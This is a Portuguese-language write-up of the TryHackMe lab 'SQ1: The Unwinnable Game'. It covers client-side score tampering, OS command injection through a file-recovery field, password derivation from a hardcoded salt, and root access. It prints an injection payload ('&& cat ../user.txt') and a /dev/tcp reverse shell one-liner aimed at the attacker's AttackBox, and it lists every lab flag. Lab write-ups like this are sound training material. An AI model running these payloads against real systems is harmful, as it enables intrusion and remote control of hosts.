# Writeup — SQ1: The Unwinnable Game (TryHackMe)

| Campo | Informação |
|---|---|
| **Sala** | [SQ1: The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d) — Side Quest do Advent of Cyber 2026 |
| **Categoria** | Web Exploitation / Command Injection / Privilege Escalation |
| **Ferramenta principal** | `nmap`, DevTools do Firefox, `netcat`, [revshells.com](https://www.revshells.com/) |
| **Host comprometido** | `10.64.165.48` (`ip-10-64-165-48.ec2.internal`) |
| **Ameaça simulada** | Portal de resgate "Cypher Creek" (jogo do Yeti) com validação client-side e injeção de comando |
| **Autor** | Mauricio Robert — CypherBaron |
| **Data do incidente** | Não se aplica (laboratório ofensivo) |

---

## 1. Contexto do incidente

Cinco profissionais de segurança de Wareville sobem a serra para tirar um mês de férias sem notebooks, mas acabam ouvindo da Sheriff Hashley a lenda de **Cypher Creek**: a cidade foi trancada por um ransomware havia cinco anos, e um portal na praça promete devolver os arquivos a quem **vencer o jogo**. Ninguém nunca venceu. A missão não é vencer o jogo de forma justa, e sim invadir a máquina por trás do portal, recuperar os arquivos e descobrir quem realmente opera o "Yeti".

Há 5 flags na máquina, no formato `THM{...}`. O escopo é só a máquina do laboratório, via VPN/AttackBox, e nenhuma flag depende de wordlist, serviço externo ou força bruta de senha.

---

## 2. Ferramentas utilizadas

| Ferramenta | Finalidade |
|---|---|
| `nmap` | Varredura de portas e identificação dos serviços do alvo |
| DevTools do Firefox (Debugger/Sources) | Leitura do `game.js` e do `sha256.js` para entender a validação da pontuação |
| Editor local (`nano`) | Edição de uma cópia do `game.js` para estudar a lógica do jogo |
| Navegador (campo "File recovery") | Exploração da injeção de comando no `/vault` |
| [revshells.com](https://www.revshells.com/) | Geração do payload de reverse shell |
| `netcat` (`nc -lvnp`) | Listener para receber as conexões de volta |

---

## 3. Respostas das perguntas

### Pergunta 1 — Claim the prize the game always promised

A varredura inicial confirma os dois serviços do alvo:

![nmap - Varredura do alvo 10.64.165.48](./images/Nmap_Scan.png)

```
Nmap scan report for ip-10-64-165-48.ec2.internal (10.64.165.48)
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.5
31337/tcp open  Elite?
  Server: Werkzeug/3.1.9 Python/3.12.3
  <title>Cypher Creek Ransom Portal</title>
```

Acessando a porta 31337, a página inicial é o jogo do Yeti: uma grade 3x3 em que é preciso clicar no Yeti antes que ele desapareça, com a Sheriff Hashley avisando que ninguém nunca venceu:

![Portal - Tela inicial do jogo do Yeti](./images/Website_Game.png)

Abrindo o DevTools (aba **Debugger**), os arquivos `game.js` e `sha256.js` revelam que a pontuação é toda calculada e validada **no navegador**. Uma cópia local do `game.js` foi editada para estudar as variáveis do jogo (`score`, `round`, `SCORE_SECRET`):

![DevTools - Edição local do game.js e nova pontuação final](./images/Game_Js_Edit.png)

```
const SCORE_SECRET = "yeti-loves-round-numbers";
let score = 0;
let round = 0;
...
function startGame() {
  score = 1000;
  ...
}
```

Como a checagem de vitória roda inteiramente no cliente, basta recarregar o jogo com o script alterado (ou sobrescrever a variável de pontuação via DevTools) para que o portal aceite a "vitória" e libere a página `/vault`, mostrando a primeira flag:

![Portal - Página /vault com a flag do jogo](./images/First_Flag.png)

```
❄ Impossible. But here you are. ❄

Nobody wins the Yeti's game. Nobody. The prize vault opened for you
anyway — and the Yeti, showman that he is, keeps his word. The Cypher
Stream still holds every file it swallowed. Name a household and the
relay will pull their files back out of the stream and restore them.

THM{never_trust_a_client_side_scoreboard}
```

> **Resposta:** `THM{never_trust_a_client_side_scoreboard}`
>
> *Observação de evidência:* os prints mostram a leitura e a edição do `game.js`, mas não o passo exato de recarregar o jogo com o valor falsificado (via sobrescrita de arquivo no DevTools, extensão ou proxy). O resultado — a página `/vault` liberada com a flag — confirma que a validação client-side foi contornada.

---

### Pergunta 2 — Your first foothold on the machine

A página `/vault` traz um formulário de **File recovery**, que recebe o nome de uma "household" e manda o servidor restaurar os arquivos dela a partir do "Cypher Stream". Testar esse campo com um operador de shell (`&&`) confirma **injeção de comando no sistema operacional**: o valor digitado é usado sem sanitização dentro de um comando no servidor.

![Portal - Injeção de comando no campo de recuperação](./images/Command_Injection_Detected.png)

```
Input:  ...eekside_inn && cat ../user.txt

[recover] searching the Cypher Stream for 'creekside_inn'...
[recover] found creekside_inn.enc (349 bytes)
[recover] decrypting bundle from the stream...
[recover] restoring files to creekside_inn... done.
[recover] creekside_inn's files are back. The Yeti keeps his word.
THM{the_stream_gives_up_its_files}
```

O comando extra (`cat ../user.txt`) foi executado pelo servidor e devolveu o conteúdo de um arquivo fora do diretório esperado, confirmando a execução arbitrária de comandos e servindo como primeira evidência de acesso à máquina.

> **Resposta:** `THM{the_stream_gives_up_its_files}`
>
> *Observação de evidência:* o payload exato (há caracteres cobertos pela seleção de texto no print) e o processo de gerar um shell interativo a partir dessa injeção — usando o gerador [revshells.com](./images/Reverse_Shell_Creator.png) — não aparecem detalhados nos prints enviados. O ganho de um shell como o usuário `relay` (confirmado na Pergunta 3) é consistente com essa mesma vulnerabilidade, usada para entregar um payload de reverse shell em vez de um comando único.

---

### Pergunta 3 — The relay left notes to itself

Já com acesso de shell como o usuário **relay**, o histórico de comandos do próprio usuário revela os passos que ele mesmo havia seguido antes:

![Terminal - Diretório home do relay, com user.txt e .bash_history](./images/User_Flag.png)

```
drwxr-x--- 5 relay relay 4.0K Nov  5 12:07 .
-rw------- 1 relay relay  164 Sep 29 06:41 .bash_history
drwxrwxr-x 4 relay relay 4.0K Nov  5 12:07 relay-app
-rw-r----- 1 relay relay   35 Nov  5 12:07 user.txt
drwxrwxr-x 5 relay relay 4.0K Sep 29 05:48 venv
```

```
$ cat .bash_history
whoami
ls -al
cd ..
ls -al
cat user.txt
cd /opt
ls -al
cd cypher-stream
ls -al
python3 keygen.py
cat flag_enum.txt
cat keygen.py
python3 keygen.py
su operator
exit
```

Repetindo o caminho indicado pelo próprio histórico, `/opt/cypher-stream` guarda um arquivo de flag deixado ali, junto do `keygen.py` que será explorado na próxima etapa:

![Terminal - /opt/cypher-stream e a flag em flag_enum.txt](./images/Third_Flag.png)

```
$ cd /opt/cypher-stream
$ ls
flag_enum.txt  keygen.py  queue  recover.sh  relay-maintenance-runner.py
$ cat flag_enum.txt
THM{the_key_was_hiding_in_the_comments}
```

> **Resposta:** `THM{the_key_was_hiding_in_the_comments}`

---

### Pergunta 4 — The same recipe, every time

O `.bash_history` do relay também mostra o comando `cat keygen.py`. Lendo o script, ele é descrito como uma "utilidade de rotação de chave" que gera a senha do usuário de manutenção **operator**:

![Terminal - Código-fonte do keygen.py e primeira tentativa de su operator](./images/Privesc_Operator.png)

```python
"""
Cypher Stream relay. Operator key rotation utility.

Internal tool. Regenerates the operator maintenance account's password
whenever the relay is re-imaged, so we never ship the same password twice
across deployments. Derives from the box's own hostname plus our fixed
rotation salt. Deterministic, no state to lose, no secret to leak in
a config file.

Do not commit the salt anywhere public. (B.)
"""
import hashlib
import socket

ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]
```

O comentário promete uma senha "nunca repetida entre deployments", mas na prática ela é só a combinação do **hostname** com um **salt fixo embutido no código** (`ROTATION_SALT`) — ou seja, para a mesma máquina, a senha gerada é sempre a mesma:

![Terminal - Execução do keygen.py e login como operator](./images/Operator_Flag.png)

```
$ python3 keygen.py
88986b5ea2e6d9c5
$ su operator
Password: 88986b5ea2e6d9c5

operator@tryhackme-2404:/opt/cypher-stream$ id
uid=1002(operator) gid=37(operator) groups=37(operator)
operator@tryhackme-2404:/opt/cypher-stream$ ls
ls: cannot open directory '.': Permission denied
operator@tryhackme-2404:/opt/cypher-stream$ cd /home
operator@tryhackme-2404:/home$ ls
operator  relay  ubuntu
operator@tryhackme-2404:/home$ cd operator
operator@tryhackme-2404:~$ ls
README  maintenance  operator.txt
operator@tryhackme-2404:~$ cat operator.txt
THM{same_recipe_every_time}
```

> **Resposta:** `THM{same_recipe_every_time}`

---

### Pergunta 5 — Who really runs the relay

Dentro da pasta `~/maintenance` de operator, um script de reverse shell foi gravado e executado. O payload usado foi um one-liner clássico de `/dev/tcp`, direcionado ao IP do AttackBox:

![Reverse Shell Generator (revshells.com), referência para o payload](./images/Reverse_Shell_Creator.png)

```
operator@tryhackme-2404:~/maintenance$ echo "sh -i >& /dev/tcp/10.64.120.80/9001 0>&1" > shell.sh
operator@tryhackme-2404:~/maintenance$ ls
shell.sh
operator@tryhackme-2404:~/maintenance$ bash shell.sh
```

Pouco depois, o listener aberto no AttackBox recebe uma conexão — mas já com privilégios de **root**, e não de operator:

![Terminal - Listener nc recebendo shell como root](./images/Privesc_to_Root.png)

```
root@ip-10-64-120-80:~# nc -lvnp 9001
Listening on 0.0.0.0 9001
Connection received on 10.64.165.48 43904
sh: 0: can't access tty; job control turned off
# id
uid=0(root) gid=0(root) groups=0(root)
```

Navegando até `/root`, o arquivo `root.txt` entrega a flag final:

![Terminal - /root e a flag final root.txt](./images/Root_Flag.png)

```
# pwd
/
# cd root
# ls
callback.conf
root.txt
snap
# cat root.txt
THM{the_yeti_trusted_too_soon}
```

> **Resposta:** `THM{the_yeti_trusted_too_soon}`
>
> *Observação de evidência:* o mecanismo exato que eleva o script gravado em `~/maintenance` para execução como root não aparece nos prints (nenhum `crontab`, `systemd timer` ou conteúdo de `callback.conf` foi capturado). A presença de `relay-maintenance-runner.py` e de uma pasta `queue` em `/opt/cypher-stream` sugere um processo de manutenção automatizado, rodando como root, que executa periodicamente arquivos deixados nessas pastas — mas isso é uma inferência, não uma confirmação direta. O arquivo `callback.conf`, visível na listagem de `/root`, pode conter a identidade de quem de fato controla o "Yeti"; seu conteúdo não foi capturado.

---

## 4. Cadeia de ataque (Kill Chain)

```
┌────────────────────────────────────────────────────────────────────────────┐
│ 1. RECONHECIMENTO (T1595.001 / T1595.002)                                  │
│    └─ nmap -sV -sC 10.64.165.48 → 22/tcp SSH, 31337/tcp HTTP               │
│       (Werkzeug/Python) "Cypher Creek Ransom Portal"                       │
└────────────────────────────────────────────────────────────────────────────┘
                                   │
                                   ▼
┌────────────────────────────────────────────────────────────────────────────┐
│ 2. BURLA DA VALIDAÇÃO CLIENT-SIDE (T1601 / lógica no navegador)            │
│    └─ Jogo do Yeti calcula e valida a pontuação em game.js, no             │
│       navegador. Editar o script local e recarregar libera o /vault        │
│       e a flag 1, sem de fato vencer o jogo no servidor                    │
└────────────────────────────────────────────────────────────────────────────┘
                                   │
                                   ▼
┌────────────────────────────────────────────────────────────────────────────┐
│ 3. ACESSO INICIAL — INJEÇÃO DE COMANDO (T1190 / CWE-78)                    │
│    └─ Campo "household" do /vault concatenado sem sanitização em           │
│       um comando do servidor; payload "household && cat ../user.txt"       │
│       lê o user.txt do usuário relay e entrega a flag 2                    │
└────────────────────────────────────────────────────────────────────────────┘
                                   │
                                   ▼
┌────────────────────────────────────────────────────────────────────────────┐
│ 4. EXECUÇÃO REMOTA E FOOTHOLD COMO relay (T1059 / T1071)                   │
│    └─ Payload de reverse shell (gerado em revshells.com) injetado          │
│       no mesmo campo, abrindo um shell interativo como relay               │
└────────────────────────────────────────────────────────────────────────────┘
                                   │
                                   ▼
┌────────────────────────────────────────────────────────────────────────────┐
│ 5. DESCOBERTA DE CREDENCIAIS (T1552.001 / T1083)                           │
│    └─ .bash_history do relay aponta para /opt/cypher-stream;               │
│       flag_enum.txt entrega a flag 3 e keygen.py expõe o segredo           │
│       ROTATION_SALT embutido no código                                     │
└────────────────────────────────────────────────────────────────────────────┘
                                   │
                                   ▼
┌────────────────────────────────────────────────────────────────────────────┐
│ 6. ESCALAÇÃO PARA operator (T1078 / T1552.001)                             │
│    └─ keygen.py deriva a senha de operator = sha256(hostname +             │
│       ROTATION_SALT)[:16], sempre igual para o mesmo host;                 │
│       su operator com o hash gerado entrega a flag 4                       │
└────────────────────────────────────────────────────────────────────────────┘
                                   │
                                   ▼
┌────────────────────────────────────────────────────────────────────────────┐
│ 7. ESCALAÇÃO PARA root (T1053 provável)                                    │
│    └─ Script de reverse shell colocado em ~/maintenance de operator        │
│       é executado por um processo com privilégios de root (inferido:       │
│       relay-maintenance-runner.py / tarefa agendada), devolvendo um        │
│       shell como root e a flag 5 em /root/root.txt                         │
└────────────────────────────────────────────────────────────────────────────┘
```

---

## 5. Quadro-resumo de respostas

| # | Pergunta | Resposta |
|---|---|---|
| 1 | Claim the prize the game always promised | `THM{never_trust_a_client_side_scoreboard}` |
| 2 | Your first foothold on the machine | `THM{the_stream_gives_up_its_files}` |
| 3 | The relay left notes to itself | `THM{the_key_was_hiding_in_the_comments}` |
| 4 | The same recipe, every time | `THM{same_recipe_every_time}` |
| 5 | Who really runs the relay | `THM{the_yeti_trusted_too_soon}` |

---

## 6. Indicadores de Comprometimento (IOCs)

| Tipo | Valor |
|---|---|
| Host alvo | `10.64.165.48` (`ip-10-64-165-48.ec2.internal`) |
| Serviço | `31337/tcp` — Werkzeug/3.1.9 Python/3.12.3, "Cypher Creek Ransom Portal" |
| Vulnerabilidade | Validação de pontuação feita no cliente (`game.js`) |
| Vulnerabilidade | Injeção de comando no campo "household" de `/vault` (File recovery) |
| Segredo exposto | `ROTATION_SALT = "ransommit-cypher-2026"`, em `/opt/cypher-stream/keygen.py` |
| Conta | `operator` — senha derivada de `sha256(hostname + ROTATION_SALT)[:16]` |
| Arquivo | `/home/operator/maintenance/shell.sh` (reverse shell que resultou em acesso root) |
| Payload | `sh -i >& /dev/tcp/10.64.120.80/9001 0>&1` |

---

## 7. Mapeamento MITRE ATT&CK

| Técnica | ID | Evidência |
|---|---|---|
| Active Scanning | T1595.001 / T1595.002 | Varredura nmap identificando portas e serviços do alvo |
| Exploit Public-Facing Application | T1190 | Injeção de comando no formulário de recuperação de arquivos |
| Command and Scripting Interpreter: Unix Shell | T1059.004 | Reverse shell via `sh -i >& /dev/tcp/...` |
| Unsecured Credentials: Credentials in Files | T1552.001 | `ROTATION_SALT` embutido em `keygen.py`, usado para derivar a senha de `operator` |
| Valid Accounts: Local Accounts | T1078.003 | Login como `operator` com a senha derivada |
| File and Directory Discovery | T1083 | Enumeração de `/opt/cypher-stream` e dos diretórios home |
| Scheduled Task/Job (inferido) | T1053 | Script colocado em `~/maintenance` executado com privilégios de root |

---

## 8. Referências

- [TryHackMe — SQ1: The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d)
- [revshells.com — Reverse Shell Generator](https://www.revshells.com/)
- [MITRE ATT&CK — T1190 Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/)
- [MITRE ATT&CK — T1552.001 Credentials in Files](https://attack.mitre.org/techniques/T1552/001/)
- [MITRE ATT&CK — T1053 Scheduled Task/Job](https://attack.mitre.org/techniques/T1053/)

---
